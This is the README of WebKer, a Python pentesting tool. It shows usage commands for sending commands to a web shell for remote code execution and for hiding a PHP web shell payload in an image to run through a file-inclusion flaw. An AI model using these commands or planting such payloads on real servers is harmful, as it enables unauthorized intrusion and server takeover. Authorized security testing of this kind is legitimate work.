<img width="2296" height="1274" alt="carbon read" src="https://github.com/user-attachments/assets/7dc277fa-2fb0-41c8-9622-d1760298713c" />

<hr/>

![version-1.1.1](https://img.shields.io/badge/version-1.1.1-green)
[![MIT](https://img.shields.io/badge/license-MIT-blue)](https://img.shields.io/badge/license-MIT-blue)
[![Python3](https://img.shields.io/badge/language-Python3-red)](https://img.shields.io/badge/language-Python3-red)

## Why I Built WebKer

WebKer is short for **Web Kerang**, an Indonesian wordplay that translates to Web Shell in English. WebKer was created as an open-source project to provide a tool for web security testing and exploitation.

The idea behind this project came from my interest in web security, particularly Remote Code Execution (RCE) vulnerabilities. When I encounter a potential RCE vulnerability during an authorized security assessment, I want to have a tool that can help me validate and investigate it.

This project is also a way for me to learn, experiment, and share what I build with the developer and cybersecurity community. WebKer is still a work in progress, and contributions, suggestions, and feedback are welcome.

**Disclaimer:** WebKer is intended for authorized security testing only. Do not use it against systems without permission.

## Features

- Do RCE via web & cli (PHP & Python)
- Insert web shell payload via image (steganography)
- Analyze metadata image

## Install

```
1. git clone https://github.com/galihap76/webker.git

2. cd webker

3. pip install -r requirements.txt

4. python3 webker.py -h
```

## Usage

- Detect RCE

```
python3 webker.py -u "http://example.com/webker.php"
```

- Do RCE via CLI

```
# GET method

python3 webker.py -u "http://example.com/webker.php?cmd=" -p cmd -m "GET" --cookie="<YOUR COOKIE>" (cookie is optional)

# POST method

python3 webker.py -u "http://example.com/webker.php" -m "POST" --cookie="<YOUR COOKIE>" (cookie is optional)
```

- Analyze Image

```
python3 webker.py -a example.png
```

- Steganography And Insert Payload

```
python3 webker.py -s example.png --payload "<?php system('whoami'); ?>" (You can change your own payload)
```

<p>These commands <i>(Analyze / Steganography And Insert Payload)</i> when embedding a web shell payload into an image and attempting to execute it through an LFI vulnerability. This technique can be used as an additional attack vector when the target is vulnerable to LFI. WebKer provides support for this functionality.
Note, if you using these commands, then your system should be have exiftool. You can download here <a href="https://exiftool.org/" target="_blank">link</a>.</p>

- Update

```
python3 webker.py --update
```

<hr/>

## Support & Contributions

WebKer is an ongoing project that will continue to receive updates, improvements, and new features whenever possible. Feedback, suggestions, and bug reports are always welcome to help improve the project. If you find WebKer useful, consider giving the repository a star. Your support is appreciated!
